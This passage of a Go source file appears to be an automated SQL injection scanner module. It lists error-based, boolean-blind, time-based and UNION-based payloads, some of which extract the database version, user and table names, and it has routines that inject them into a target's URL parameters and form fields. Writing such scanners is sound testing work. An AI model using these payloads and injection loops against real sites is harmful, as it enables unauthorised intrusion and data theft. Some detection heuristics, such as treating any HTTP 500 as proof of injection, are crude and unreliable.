package modules

import (
	"fmt"
	"io"
	"log"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/yourusername/onyxspear/models"
)

// SQLInjectionScanner performs SQL injection vulnerability testing
type SQLInjectionScanner struct {
	Target             string
	Timeout            time.Duration
	EnabledTechniques  []string       // ["error", "boolean", "time", "union"]
	FormDiscovery      *FormDiscovery // For POST form testing (comprehensive mode)
	MaxPayloadsPerType int            // Limit number of payloads per technique
	client             *http.Client   // HTTP client for requests
}

// PayloadPair represents a true/false payload pair for boolean-based blind SQLi testing
type PayloadPair struct {
	True  string // Payload that should return TRUE (normal response)
	False string // Payload that should return FALSE (different response)
}

// NewSQLInjectionScanner creates a new SQL injection scanner for SIMPLE/FAST mode
// This constructor is used by FastWorker for quick error-based detection only
func NewSQLInjectionScanner(target string) *SQLInjectionScanner {
	return &SQLInjectionScanner{
		Target:             target,
		Timeout:            15 * time.Second,
		EnabledTechniques:  []string{"error"}, // Simple mode: error-based only
		MaxPayloadsPerType: 5,                 // Test only 5 most effective payloads
		client:             createHTTPClient(15 * time.Second),
	}
}

// NewComprehensiveSQLInjectionScanner creates a new SQL injection scanner for COMPREHENSIVE mode
// This constructor is used by ComprehensiveWorker for deep analysis with all techniques
func NewComprehensiveSQLInjectionScanner(target string) *SQLInjectionScanner {
	scanner := &SQLInjectionScanner{
		Target:             target,
		Timeout:            30 * time.Second,
		EnabledTechniques:  []string{"error", "boolean", "time", "union"}, // All techniques
		MaxPayloadsPerType: 15,                                            // More comprehensive payload testing
		client:             createHTTPClient(30 * time.Second),
	}

	// Initialize form discovery for POST testing (comprehensive mode only)
	// We'll set this up later when we need it
	// scanner.FormDiscovery = NewFormDiscovery(target, nil)

	return scanner
}

// createHTTPClient creates an HTTP client with specified timeout
func createHTTPClient(timeout time.Duration) *http.Client {
	return &http.Client{
		Timeout: timeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			// Follow redirects but limit to 5
			if len(via) >= 5 {
				return fmt.Errorf("too many redirects")
			}
			return nil
		},
	}
}

// ========================================
// PAYLOAD FUNCTIONS
// ========================================

// ErrorBasedPayloads returns database-agnostic SQL injection payloads for error-based detection
// These payloads trigger SQL syntax errors that get reflected in the response
func (si *SQLInjectionScanner) ErrorBasedPayloads() []string {
	return []string{
		// Basic syntax breakers - triggers errors in all databases
		"'",
		"\"",
		"`",

		// OR-based injection - most common SQLi pattern
		"' OR '1'='1",
		"' OR 1=1--",
		"\" OR \"1\"=\"1",
		"\" OR 1=1--",
		"' OR 'x'='x",
		"') OR ('1'='1",

		// Comment injection - tests if comments work
		"'; --",
		"\"; --",
		"' /*",
		"*/ OR '1'='1' /*",

		// UNION errors - wrong column count triggers errors
		"' UNION SELECT NULL--",
		"' UNION SELECT NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL--",

		// Mathematical/Type conversion errors
		"' AND 1=CONVERT(int, 'text')--",    // MSSQL
		"' AND 1=CAST('text' AS INTEGER)--", // PostgreSQL/MySQL

		// Stacked query indicators
		"'; SELECT SLEEP(0)--",
		"'; WAITFOR DELAY '00:00:00'--",

		// Escape attempts
		"\\'",
		"\\\"",
		"%%27", // URL encoded '
	}
}

// BooleanBlindPayloads returns payload pairs for boolean-based blind SQL injection testing
// Each pair has a TRUE payload (normal response) and FALSE payload (different response)
func (si *SQLInjectionScanner) BooleanBlindPayloads() []PayloadPair {
	return []PayloadPair{
		// String comparison - most reliable
		{True: "' AND '1'='1", False: "' AND '1'='2"},
		{True: "' AND 'x'='x", False: "' AND 'x'='y"},
		{True: "\" AND \"1\"=\"1", False: "\" AND \"1\"=\"2"},

		// Numeric comparison
		{True: "' AND 1=1--", False: "' AND 1=2--"},
		{True: " AND 1=1", False: " AND 1=2"},
		{True: " AND 'a'='a'", False: " AND 'a'='b'"},

		// OR-based - TRUE should return more results
		{True: "' OR '1'='1'--", False: "' OR '1'='2'--"},
		{True: "' OR 1=1--", False: "' OR 1=2--"},

		// Parenthesis handling
		{True: "') AND ('1'='1", False: "') AND ('1'='2"},
		{True: "\") AND (\"1\"=\"1", False: "\") AND (\"1\"=\"2"},

		// Substring/Function testing (verifies SQL is executing)
		{True: "' AND SUBSTRING('test',1,1)='t'--", False: "' AND SUBSTRING('test',1,1)='x'--"},
		{True: "' AND ASCII('A')=65--", False: "' AND ASCII('A')=66--"},

		// Version string comparison (DB-agnostic)
		{True: "' AND 1=1 AND '1'='1", False: "' AND 1=2 AND '1'='1"},
	}
}

// TimeBasedPayloads returns time-based blind SQL injection payloads
// These payloads cause deliberate delays (5 seconds) that can be measured
func (si *SQLInjectionScanner) TimeBasedPayloads() []string {
	return []string{
		// MySQL time delays
		"' AND SLEEP(5)--",
		"' OR SLEEP(5)--",
		"1' AND SLEEP(5)--",
		"\" AND SLEEP(5)--",
		"1 AND SLEEP(5)",

		// PostgreSQL time delays
		"' AND pg_sleep(5)--",
		"'; SELECT pg_sleep(5)--",
		"1' AND pg_sleep(5)--",

		// Microsoft SQL Server time delays
		"'; WAITFOR DELAY '00:00:05'--",
		"' WAITFOR DELAY '00:00:05'--",
		"1'; WAITFOR DELAY '00:00:05'--",

		// Oracle time delays
		"' AND DBMS_LOCK.SLEEP(5)--",
		"1' AND DBMS_LOCK.SLEEP(5)--",

		// Universal - if benchmark exists (MySQL)
		"' AND BENCHMARK(50000000,MD5('A'))--",

		// IF-based conditional delays (MySQL)
		"' AND IF(1=1,SLEEP(5),0)--",
		"' AND (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END)--",

		// Subquery delays
		"' AND (SELECT * FROM (SELECT(SLEEP(5)))A)--",
	}
}

// UnionBasedPayloads returns UNION-based SQL injection payloads
// These attempt to extract data using UNION SELECT statements
func (si *SQLInjectionScanner) UnionBasedPayloads() []string {
	return []string{
		// Column count enumeration - finds number of columns
		"' UNION SELECT NULL--",
		"' UNION SELECT NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL--",

		// Database version extraction (DB-agnostic attempts)
		"' UNION SELECT @@version--", // MySQL/MSSQL
		"' UNION SELECT version()--", // PostgreSQL
		"' UNION SELECT @@version,NULL--",
		"' UNION SELECT version(),NULL--",

		// User extraction
		"' UNION SELECT user()--",            // MySQL
		"' UNION SELECT current_user--",      // PostgreSQL
		"' UNION SELECT SYSTEM_USER--",       // MSSQL
		"' UNION SELECT user(),database()--", // MySQL combo

		// Database name extraction
		"' UNION SELECT database()--",         // MySQL
		"' UNION SELECT current_database()--", // PostgreSQL
		"' UNION SELECT DB_NAME()--",          // MSSQL

		// Table enumeration
		"' UNION SELECT table_name FROM information_schema.tables--",
		"' UNION SELECT table_name,NULL FROM information_schema.tables--",

		// ORDER BY column enumeration (alternative technique)
		"' ORDER BY 1--",
		"' ORDER BY 5--",
		"' ORDER BY 10--",
		"' ORDER BY 20--", // Likely to error if < 20 columns
	}
}

// ========================================
// DETECTION STRATEGIES
// ========================================

// detectErrorBased detects error-based SQL injection by looking for database error patterns
// Returns true if SQL error is detected in the response
func (si *SQLInjectionScanner) detectErrorBased(response string, statusCode int) (bool, string) {
	// Database error patterns (works across MySQL, PostgreSQL, MSSQL, Oracle)
	errorPatterns := []string{
		// MySQL errors
		"SQL syntax", "mysql_fetch", "mysql_", "MySQL",
		"Warning: mysql", "MySQLSyntaxErrorException",
		"valid MySQL result", "MySqlClient",

		// PostgreSQL errors
		"PostgreSQL", "pg_query", "pg_exec", "psql",
		"unterminated quoted string", "syntax error at or near",
		"PostgreSQL query failed", "org.postgresql.util.PSQLException",

		// Microsoft SQL Server errors
		"Microsoft OLE DB Provider", "ODBC SQL Server Driver",
		"SQLServer JDBC Driver", "Unclosed quotation mark",
		"Incorrect syntax near", "[SQL Server]",
		"System.Data.SqlClient.SqlException", "Microsoft SQL Native Client",

		// Oracle errors
		"ORA-", "Oracle", "SQLSTATE", "quoted string not properly terminated",
		"OracleException", "oracle.jdbc.driver",

		// Generic SQL errors
		"syntax error", "SQL error", "database error",
		"unexpected end of SQL command", "unclosed quotation",
		"you have an error in your SQL syntax",
		"supplied argument is not a valid",
		"on MySQL result index",
		"Error Executing Database Query",
	}

	responseLower := strings.ToLower(response)

	// Check for database error patterns in response body
	for _, pattern := range errorPatterns {
		if strings.Contains(responseLower, strings.ToLower(pattern)) {
			return true, fmt.Sprintf("SQL error pattern detected: '%s' found in response", pattern)
		}
	}

	// HTTP 500 errors often indicate SQL error on backend
	if statusCode == 500 {
		return true, "HTTP 500 Internal Server Error (possible SQL error on backend)"
	}

	return false, ""
}

// detectBooleanBased detects boolean-based blind SQL injection by comparing responses
// Compares baseline (normal), TRUE payload, and FALSE payload responses
func (si *SQLInjectionScanner) detectBooleanBased(
	baselineResponse string,
	trueResponse string,
	falseResponse string,
) (bool, string) {
	baselineLen := len(baselineResponse)
	trueLen := len(trueResponse)
	falseLen := len(falseResponse)

	// Calculate difference thresholds (5% of baseline length)
	threshold := baselineLen / 20
	if threshold < 100 {
		threshold = 100 // Minimum 100 bytes difference
	}

	// Calculate differences from baseline
	trueDiff := abs(trueLen - baselineLen)
	falseDiff := abs(falseLen - baselineLen)

	// Boolean blind detection logic:
	// - TRUE response should be similar to baseline (small difference)
	// - FALSE response should be significantly different from baseline
	// This indicates the SQL condition is being evaluated

	if trueDiff < threshold && falseDiff > threshold {
		return true, fmt.Sprintf(
			"Boolean-based blind SQLi detected (baseline: %d bytes, TRUE: %d bytes [diff: %d], FALSE: %d bytes [diff: %d])",
			baselineLen, trueLen, trueDiff, falseLen, falseDiff,
		)
	}

	// Alternative check: TRUE and FALSE responses differ significantly from each other
	trueVsFalseDiff := abs(trueLen - falseLen)
	if trueVsFalseDiff > threshold {
		// Additional verification: check if content actually differs
		if !strings.Contains(trueResponse, falseResponse) && !strings.Contains(falseResponse, trueResponse) {
			return true, fmt.Sprintf(
				"Boolean-based blind SQLi detected (TRUE: %d bytes, FALSE: %d bytes, difference: %d bytes)",
				trueLen, falseLen, trueVsFalseDiff,
			)
		}
	}

	return false, ""
}

// detectTimeBased detects time-based blind SQL injection by measuring response delays
// Compares baseline response time with payload response time
func (si *SQLInjectionScanner) detectTimeBased(
	baselineDuration time.Duration,
	testDuration time.Duration,
	expectedDelay time.Duration,
) (bool, string) {
	// Expected delay is typically 5 seconds (from payload like SLEEP(5))
	actualDelay := testDuration - baselineDuration

	// Tolerance: ±1 second (accounts for network jitter)
	tolerance := 1 * time.Second
	minExpected := expectedDelay - tolerance
	maxExpected := expectedDelay + tolerance

	// If actual delay is within expected range, SQLi is confirmed
	if actualDelay >= minExpected && actualDelay <= maxExpected {
		return true, fmt.Sprintf(
			"Time-based blind SQLi detected (baseline: %.2fs, test: %.2fs, delay: %.2fs, expected: %.2fs)",
			baselineDuration.Seconds(),
			testDuration.Seconds(),
			actualDelay.Seconds(),
			expectedDelay.Seconds(),
		)
	}

	// Additional check: if delay is significantly longer (even if not exact)
	// This handles cases where server is slow but still shows injection
	if actualDelay >= expectedDelay*80/100 { // 80% of expected delay
		return true, fmt.Sprintf(
			"Time-based blind SQLi detected (partial delay - baseline: %.2fs, test: %.2fs, delay: %.2fs)",
			baselineDuration.Seconds(),
			testDuration.Seconds(),
			actualDelay.Seconds(),
		)
	}

	return false, ""
}

// detectUnionBased detects UNION-based SQL injection by looking for extracted data
// Checks if database information appears in the response
func (si *SQLInjectionScanner) detectUnionBased(response string, statusCode int) (bool, string) {
	responseLower := strings.ToLower(response)

	// Success indicators - database information leaked in response
	successPatterns := []string{
		"@@version",          // MySQL/MSSQL version variable
		"version()",          // PostgreSQL version function
		"current_user",       // PostgreSQL current user
		"system_user",        // MSSQL system user
		"user()",             // MySQL user function
		"database()",         // MySQL database function
		"current_database",   // PostgreSQL database function
		"db_name()",          // MSSQL database name
		"information_schema", // Standard SQL schema
		"mysql.user",         // MySQL user table
		"pg_catalog",         // PostgreSQL catalog
		"sys.databases",      // MSSQL system databases
	}

	// Check if any database information appears in response
	for _, pattern := range successPatterns {
		if strings.Contains(responseLower, strings.ToLower(pattern)) {
			return true, fmt.Sprintf("UNION-based SQLi detected: database information '%s' found in response", pattern)
		}
	}

	// ORDER BY column enumeration errors
	orderByErrors := []string{
		"unknown column",
		"invalid column",
		"order by position",
		"column reference",
		"ORDER BY position",
		"Unknown column",
		"bad column",
	}

	for _, pattern := range orderByErrors {
		if strings.Contains(responseLower, strings.ToLower(pattern)) {
			return true, fmt.Sprintf("UNION-based SQLi detected: ORDER BY column enumeration error '%s'", pattern)
		}
	}

	// Check for NULL values appearing in unexpected places
	// This can indicate successful UNION SELECT NULL
	if strings.Count(response, "NULL") > 3 || strings.Count(response, "null") > 3 {
		return true, "UNION-based SQLi detected: multiple NULL values in response (possible UNION SELECT NULL)"
	}

	return false, ""
}

// abs returns absolute value of an integer
func abs(x int) int {
	if x < 0 {
		return -x
	}
	return x
}

// ========================================
// GET PARAMETER TESTING
// ========================================

// testGETParameters tests all URL parameters for SQL injection
// Uses parallel goroutines for faster scanning
func (si *SQLInjectionScanner) testGETParameters(parsedURL *url.URL) []*models.TaskResult {
	var results []*models.TaskResult
	var resultsMutex sync.Mutex
	var wg sync.WaitGroup

	// Get list of parameters to test
	testParams := si.getTestParameters(parsedURL)

	if len(testParams) == 0 {
		log.Printf("[SQLi] No URL parameters found to test")
		return results
	}

	log.Printf("[SQLi] Testing %d GET parameters: %v", len(testParams), testParams)

	// Test each parameter in parallel
	for _, param := range testParams {
		wg.Add(1)

		go func(paramName string) {
			defer wg.Done()

			// Test each enabled technique for this parameter
			for _, technique := range si.EnabledTechniques {
				result := si.testParameter(parsedURL, paramName, technique)

				if result != nil {
					resultsMutex.Lock()
					results = append(results, result)
					resultsMutex.Unlock()

					log.Printf("[SQLi] ✓ Found %s SQLi in parameter '%s'", technique, paramName)

					// Stop testing this parameter after first vulnerability found
					break
				}
			}
		}(param)
	}

	wg.Wait()
	return results
}

// testParameter tests a specific URL parameter with a specific technique
func (si *SQLInjectionScanner) testParameter(parsedURL *url.URL, param string, technique string) *models.TaskResult {
	switch technique {
	case "error":
		return si.testErrorBasedGET(parsedURL, param)
	case "boolean":
		return si.testBooleanBasedGET(parsedURL, param)
	case "time":
		return si.testTimeBasedGET(parsedURL, param)
	case "union":
		return si.testUnionBasedGET(parsedURL, param)
	default:
		log.Printf("[SQLi] WARNING: Unknown technique '%s'", technique)
		return nil
	}
}

// testErrorBasedGET tests a URL parameter for error-based SQL injection
func (si *SQLInjectionScanner) testErrorBasedGET(parsedURL *url.URL, param string) *models.TaskResult {
	payloads := si.ErrorBasedPayloads()

	// Limit payloads based on MaxPayloadsPerType
	if len(payloads) > si.MaxPayloadsPerType {
		payloads = payloads[:si.MaxPayloadsPerType]
	}

	for _, payload := range payloads {
		// Build test URL with payload in parameter
		testURL := si.buildTestURL(parsedURL, param, payload)

		// Make HTTP request
		response, statusCode, err := si.makeHTTPRequest(testURL)
		if err != nil {
			continue // Skip on error
		}

		// Detect SQL injection
		vulnerable, evidence := si.detectErrorBased(response, statusCode)
		if vulnerable {
			return &models.TaskResult{
				Module:      "sql_injection",
				Title:       fmt.Sprintf("SQL Injection in URL Parameter: %s", param),
				Description: fmt.Sprintf("Error-based SQL injection detected in GET parameter '%s'", param),
				Severity:    "critical",
				Evidence: models.JSONB{
					"target":      testURL,
					"parameter":   param,
					"payload":     payload,
					"technique":   "error-based",
					"evidence":    evidence,
					"attack_type": "sql_injection",
					"method":      "GET",
				},
				Remediation: "Use parameterized queries (prepared statements) or stored procedures. Never concatenate user input directly into SQL queries. Implement input validation and sanitization.",
			}
		}
	}

	return nil
}

// testBooleanBasedGET tests a URL parameter for boolean-based blind SQL injection
func (si *SQLInjectionScanner) testBooleanBasedGET(parsedURL *url.URL, param string) *models.TaskResult {
	payloadPairs := si.BooleanBlindPayloads()

	// Limit payloads based on MaxPayloadsPerType
	if len(payloadPairs) > si.MaxPayloadsPerType {
		payloadPairs = payloadPairs[:si.MaxPayloadsPerType]
	}

	// First, get baseline response (normal request without payload)
	baselineURL := parsedURL.String()
	baselineResponse, _, err := si.makeHTTPRequest(baselineURL)
	if err != nil {
		return nil
	}

	for _, pair := range payloadPairs {
		// Build test URLs with TRUE and FALSE payloads
		trueURL := si.buildTestURL(parsedURL, param, pair.True)
		falseURL := si.buildTestURL(parsedURL, param, pair.False)

		// Make HTTP requests
		trueResponse, _, err1 := si.makeHTTPRequest(trueURL)
		falseResponse, _, err2 := si.makeHTTPRequest(falseURL)

		if err1 != nil || err2 != nil {
			continue // Skip on error
		}

		// Detect SQL injection
		vulnerable, evidence := si.detectBooleanBased(baselineResponse, trueResponse, falseResponse)
		if vulnerable {
			return &models.TaskResult{
				Module:      "sql_injection",
				Title:       fmt.Sprintf("Blind SQL Injection in URL Parameter: %s", param),
				Description: fmt.Sprintf("Boolean-based blind SQL injection detected in GET parameter '%s'", param),
				Severity:    "critical",
				Evidence: models.JSONB{
					"target":        parsedURL.String(),
					"parameter":     param,
					"payload_true":  pair.True,
					"payload_false": pair.False,
					"technique":     "boolean-based blind",
					"evidence":      evidence,
					"attack_type":   "sql_injection",
					"method":        "GET",
				},
				Remediation: "Use parameterized queries (prepared statements) or stored procedures. Never concatenate user input directly into SQL queries. Implement input validation and sanitization.",
			}
		}
	}

	return nil
}

// testTimeBasedGET tests a URL parameter for time-based blind SQL injection
func (si *SQLInjectionScanner) testTimeBasedGET(parsedURL *url.URL, param string) *models.TaskResult {
	payloads := si.TimeBasedPayloads()

	// Limit payloads based on MaxPayloadsPerType
	if len(payloads) > si.MaxPayloadsPerType {
		payloads = payloads[:si.MaxPayloadsPerType]
	}

	// Get baseline timing (normal request without payload)
	baselineURL := parsedURL.String()
	_, baselineDuration, err := si.makeHTTPRequestWithTiming(baselineURL)
	if err != nil {
		return nil
	}

	// Expected delay from time-based payloads (5 seconds)
	expectedDelay := 5 * time.Second

	for _, payload := range payloads {
		// Build test URL with payload
		testURL := si.buildTestURL(parsedURL, param, payload)

		// Make HTTP request and measure time
		_, testDuration, err := si.makeHTTPRequestWithTiming(testURL)
		if err != nil {
			continue // Skip on error
		}

		// Detect SQL injection
		vulnerable, evidence := si.detectTimeBased(baselineDuration, testDuration, expectedDelay)
		if vulnerable {
			return &models.TaskResult{
				Module:      "sql_injection",
				Title:       fmt.Sprintf("Time-Based Blind SQL Injection in URL Parameter: %s", param),
				Description: fmt.Sprintf("Time-based blind SQL injection detected in GET parameter '%s'", param),
				Severity:    "critical",
				Evidence: models.JSONB{
					"target":      testURL,
					"parameter":   param,
					"payload":     payload,
					"technique":   "time-based blind",
					"evidence":    evidence,
					"attack_type": "sql_injection",
					"method":      "GET",
				},
				Remediation: "Use parameterized queries (prepared statements) or stored procedures. Never concatenate user input directly into SQL queries. Implement input validation and sanitization.",
			}
		}
	}

	return nil
}

// testUnionBasedGET tests a URL parameter for UNION-based SQL injection
func (si *SQLInjectionScanner) testUnionBasedGET(parsedURL *url.URL, param string) *models.TaskResult {
	payloads := si.UnionBasedPayloads()

	// Limit payloads based on MaxPayloadsPerType
	if len(payloads) > si.MaxPayloadsPerType {
		payloads = payloads[:si.MaxPayloadsPerType]
	}

	for _, payload := range payloads {
		// Build test URL with payload
		testURL := si.buildTestURL(parsedURL, param, payload)

		// Make HTTP request
		response, statusCode, err := si.makeHTTPRequest(testURL)
		if err != nil {
			continue // Skip on error
		}

		// Detect SQL injection
		vulnerable, evidence := si.detectUnionBased(response, statusCode)
		if vulnerable {
			return &models.TaskResult{
				Module:      "sql_injection",
				Title:       fmt.Sprintf("UNION-Based SQL Injection in URL Parameter: %s", param),
				Description: fmt.Sprintf("UNION-based SQL injection detected in GET parameter '%s'", param),
				Severity:    "critical",
				Evidence: models.JSONB{
					"target":      testURL,
					"parameter":   param,
					"payload":     payload,
					"technique":   "union-based",
					"evidence":    evidence,
					"attack_type": "sql_injection",
					"method":      "GET",
				},
				Remediation: "Use parameterized queries (prepared statements) or stored procedures. Never concatenate user input directly into SQL queries. Implement input validation and sanitization.",
			}
		}
	}

	return nil
}

// getTestParameters returns list of URL parameters to test
// Includes existing parameters plus common parameter names
func (si *SQLInjectionScanner) getTestParameters(parsedURL *url.URL) []string {
	var params []string
	seen := make(map[string]bool)

	// Add existing URL parameters
	query := parsedURL.Query()
	for key := range query {
		if !seen[key] {
			params = append(params, key)
			seen[key] = true
		}
	}

	// Add common parameter names if URL has no parameters
	if len(params) == 0 {
		commonParams := []string{"id", "page", "search", "query", "q", "user", "name", "category", "item"}
		for _, param := range commonParams {
			params = append(params, param)
		}
	}

	return params
}

// buildTestURL builds a test URL with payload injected into specified parameter
func (si *SQLInjectionScanner) buildTestURL(parsedURL *url.URL, param string, payload string) string {
	// Clone the URL to avoid modifying original
	testURL := *parsedURL
	query := testURL.Query()

	// Set the parameter with payload
	query.Set(param, payload)
	testURL.RawQuery = query.Encode()

	return testURL.String()
}

// makeHTTPRequest makes an HTTP GET request and returns response body and status code
func (si *SQLInjectionScanner) makeHTTPRequest(url string) (string, int, error) {
	resp, err := si.client.Get(url)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", resp.StatusCode, err
	}

	return string(body), resp.StatusCode, nil
}

// makeHTTPRequestWithTiming makes an HTTP GET request and measures response time
func (si *SQLInjectionScanner) makeHTTPRequestWithTiming(url string) (string, time.Duration, error) {
	start := time.Now()

	resp, err := si.client.Get(url)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	duration := time.Since(start)

	if err != nil {
		return "", duration, err
	}

	return string(body), duration, nil
}

// ========================================
// POST FORM TESTING
// ========================================

// testPOSTForms tests all discovered forms for SQL injection
// Only runs in comprehensive mode
func (si *SQLInjectionScanner) testPOSTForms(forms []DiscoveredForm) []*models.TaskResult {
	var results []*models.TaskResult
	var resultsMutex sync.Mutex
	var wg sync.WaitGroup

	if len(forms) == 0 {
		log.Printf("[SQLi] No forms found to test")
		return results
	}

	// Count total fields to test
	totalFields := 0
	for _, form := range forms {
		for _, field := range form.Fields {
			if si.isTestableField(field) {
				totalFields++
			}
		}
	}

	log.Printf("[SQLi] Testing %d testable fields across %d forms for SQL injection", totalFields, len(forms))

	// Semaphore to limit concurrent form tests (max 3)
	maxConcurrent := 3
	semaphore := make(chan struct{}, maxConcurrent)

	// Test each form and its fields
	for _, form := range forms {
		for _, field := range form.Fields {
			// Only test text-based input fields (skip file uploads, submit buttons, etc.)
			if !si.isTestableField(field) {
				continue
			}

			wg.Add(1)

			go func(f DiscoveredForm, fld FormField) {
				defer wg.Done()

				// Acquire semaphore
				semaphore <- struct{}{}
				defer func() { <-semaphore }()

				// Test each enabled technique for this field
				for _, technique := range si.EnabledTechniques {
					result := si.testFormField(f, fld, technique)

					if result != nil {
						resultsMutex.Lock()
						results = append(results, result)
						resultsMutex.Unlock()

						log.Printf("[SQLi] ✓ Found %s SQLi in form field '%s'", technique, fld.Name)

						// Stop testing this field after first vulnerability found
						break
					}
				}
			}(form, field)
		}
	}

	wg.Wait()
	return results
}

// isTestableField checks if a form field should be tested for SQL injection
// Only test text-based input fields
func (si *SQLInjectionScanner) isTestableField(field FormField) bool {
	// Test these field types
	testableTypes := []string{"text", "search", "email", "tel", "url", "password", "textarea", "number"}

	for _, tType := range testableTypes {
		if field.Type == tType {
			return true
		}
	}

	return false
}

// testFormField tests a specific form field with a specific technique
func (si *SQLInjectionScanner) testFormField(form DiscoveredForm, field FormField, technique string) *models.TaskResult {
	switch technique {
	case "error":
		return si.testErrorBasedPOST(form, field)
	case "boolean":
		return si.testBooleanBasedPOST(form, field)
	case "time":
		return si.testTimeBasedPOST(form, field)
	case "union":
		return si.testUnionBasedPOST(form, field)
	default:
		log.Printf("[SQLi] WARNING: Unknown technique '%s'", technique)
		return nil
	}
}

// testErrorBasedPOST tests a form field for error-based SQL injection
func (si *SQLInjectionScanner) testErrorBasedPOST(form DiscoveredForm, field FormField) *models.TaskResult {
	payloads := si.ErrorBasedPayloads()

	// Limit payloads based on MaxPayloadsPerType
	if len(payloads) > si.MaxPayloadsPerType {
		payloads = payloads[:si.MaxPayloadsPerType]
	}

	for _, payload := range payloads {
		// Build form data with payload in this field
		formData := url.Values{}
		formData.Set(field.Name, payload)

		// Submit form via HTTP POST
		response, statusCode, err := si.submitPOSTForm(form.Action, formData)
		if err != nil {
			continue // Skip on error
		}

		// Detect SQL injection
		vulnerable, evidence := si.detectErrorBased(response, statusCode)
		if vulnerable {
			return &models.TaskResult{
				Module:      "sql_injection",
				Title:       fmt.Sprintf("SQL Injection in Form Field: %s", field.Name),
				Description: fmt.Sprintf("Error-based SQL injection detected in POST form field '%s'", field.Name),
				Severity:    "critical",
				Evidence: models.JSONB{
					"form_url":    form.URL,
					"form_action": form.Action,
					"form_name":   form.Name,
					"field_name":  field.Name,
					"field_type":  field.Type,
					"payload":     payload,
					"technique":   "error-based",
					"evidence":    evidence,
					"attack_type": "sql_injection",
					"method":      "POST",
				},
				Remediation: "Use parameterized queries (prepared statements) or stored procedures. Never concatenate user input directly into SQL queries. Implement input validation and sanitization.",
			}
		}
	}

	return nil
}

// testBooleanBasedPOST tests a form field for boolean-based blind SQL injection
func (si *SQLInjectionScanner) testBooleanBasedPOST(form DiscoveredForm, field FormField) *models.TaskResult {
	payloadPairs := si.BooleanBlindPayloads()

	// Limit payloads based on MaxPayloadsPerType
	if len(payloadPairs) > si.MaxPayloadsPerType {
		payloadPairs = payloadPairs[:si.MaxPayloadsPerType]
	}

	// Get baseline response (submit with normal value)
	baselineData := url.Values{}
	baselineData.Set(field.Name, "test")
	baselineResponse, _, err := si.submitPOSTForm(form.Action, baselineData)
	if err != nil {
		return nil
	}

	for _, pair := range payloadPairs {
		// Submit with TRUE payload
		trueData := url.Values{}
		trueData.Set(field.Name, pair.True)
		trueResponse, _, err1 := si.submitPOSTForm(form.Action, trueData)

		// Submit with FALSE payload
		falseData := url.Values{}
		falseData.Set(field.Name, pair.False)
		falseResponse, _, err2 := si.submitPOSTForm(form.Action, falseData)

		if err1 != nil || err2 != nil {
			continue // Skip on error
		}

		// Detect SQL injection
		vulnerable, evidence := si.detectBooleanBased(baselineResponse, trueResponse, falseResponse)
		if vulnerable {
			return &models.TaskResult{
				Module:      "sql_injection",
				Title:       fmt.Sprintf("Blind SQL Injection in Form Field: %s", field.Name),
				Description: fmt.Sprintf("Boolean-based blind SQL injection detected in POST form field '%s'", field.Name),
				Severity:    "critical",
				Evidence: models.JSONB{
					"form_url":      form.URL,
					"form_action":   form.Action,
					"form_name":     form.Name,
					"field_name":    field.Name,
					"field_type":    field.Type,
					"payload_true":  pair.True,
					"payload_false": pair.False,
					"technique":     "boolean-based blind",
					"evidence":      evidence,
					"attack_type":   "sql_injection",
					"method":        "POST",
				},
				Remediation: "Use parameterized queries (prepared statements) or stored procedures. Never concatenate user input directly into SQL queries. Implement input validation and sanitization.",
			}
		}
	}

	return nil
}

// testTimeBasedPOST tests a form field for time-based blind SQL injection
func (si *SQLInjectionScanner) testTimeBasedPOST(form DiscoveredForm, field FormField) *models.TaskResult {
	payloads := si.TimeBasedPayloads()

	// Limit payloads based on MaxPayloadsPerType
	if len(payloads) > si.MaxPayloadsPerType {
		payloads = payloads[:si.MaxPayloadsPerType]
	}

	// Get baseline timing (submit with normal value)
	baselineData := url.Values{}
	baselineData.Set(field.Name, "test")
	_, baselineDuration, err := si.submitPOSTFormWithTiming(form.Action, baselineData)
	if err != nil {
		return nil
	}

	// Expected delay from time-based payloads (5 seconds)
	expectedDelay := 5 * time.Second

	for _, payload := range payloads {
		// Submit with payload and measure time
		testData := url.Values{}
		testData.Set(field.Name, payload)
		_, testDuration, err := si.submitPOSTFormWithTiming(form.Action, testData)
		if err != nil {
			continue // Skip on error
		}

		// Detect SQL injection
		vulnerable, evidence := si.detectTimeBased(baselineDuration, testDuration, expectedDelay)
		if vulnerable {
			return &models.TaskResult{
				Module:      "sql_injection",
				Title:       fmt.Sprintf("Time-Based Blind SQL Injection in Form Field: %s", field.Name),
				Description: fmt.Sprintf("Time-based blind SQL injection detected in POST form field '%s'", field.Name),
				Severity:    "critical",
				Evidence: models.JSONB{
					"form_url":    form.URL,
					"form_action": form.Action,
					"form_name":   form.Name,
					"field_name":  field.Name,
					"field_type":  field.Type,
					"payload":     payload,
					"technique":   "time-based blind",
					"evidence":    evidence,
					"attack_type": "sql_injection",
					"method":      "POST",
				},
				Remediation: "Use parameterized queries (prepared statements) or stored procedures. Never concatenate user input directly into SQL queries. Implement input validation and sanitization.",
			}
		}
	}

	return nil
}

// testUnionBasedPOST tests a form field for UNION-based SQL injection
func (si *SQLInjectionScanner) testUnionBasedPOST(form DiscoveredForm, field FormField) *models.TaskResult {
	payloads := si.UnionBasedPayloads()

	// Limit payloads based on MaxPayloadsPerType
	if len(payloads) > si.MaxPayloadsPerType {
		payloads = payloads[:si.MaxPayloadsPerType]
	}

	for _, payload := range payloads {
		// Build form data with payload
		formData := url.Values{}
		formData.Set(field.Name, payload)

		// Submit form via HTTP POST
		response, statusCode, err := si.submitPOSTForm(form.Action, formData)
		if err != nil {
			continue // Skip on error
		}

		// Detect SQL injection
		vulnerable, evidence := si.detectUnionBased(response, statusCode)
		if vulnerable {
			return &models.TaskResult{
				Module:      "sql_injection",
				Title:       fmt.Sprintf("UNION-Based SQL Injection in Form Field: %s", field.Name),
				Description: fmt.Sprintf("UNION-based SQL injection detected in POST form field '%s'", field.Name),
				Severity:    "critical",
				Evidence: models.JSONB{
					"form_url":    form.URL,
